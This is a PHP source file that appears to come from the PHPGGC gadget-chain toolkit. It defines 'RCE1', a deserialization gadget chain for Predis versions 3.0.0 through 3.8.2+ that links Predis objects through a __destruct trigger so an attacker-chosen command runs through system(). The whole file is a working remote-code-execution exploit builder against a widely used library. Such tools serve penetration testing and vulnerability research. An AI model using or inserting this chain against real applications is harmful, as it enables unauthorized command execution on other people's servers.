<?php

namespace GadgetChain\Predis;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '3.0.0 <= 3.8.2+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through system(). An exception is thrown after it has run.';

    public function generate(array $parameters)
    {
        $loop = new \Predis\Consumer\PubSub\DispatcherLoop($parameters['command']);
        $processor = new \Predis\Command\Processor\KeyPrefixProcessor([$loop, 'run']);
        $factory = new \Predis\Command\RedisFactory($processor);
        $client = new \Predis\Client($factory);
        $container = new \Predis\Command\Container\ACL($client);

        return new \Predis\Connection\StreamConnection($container);
    }
}
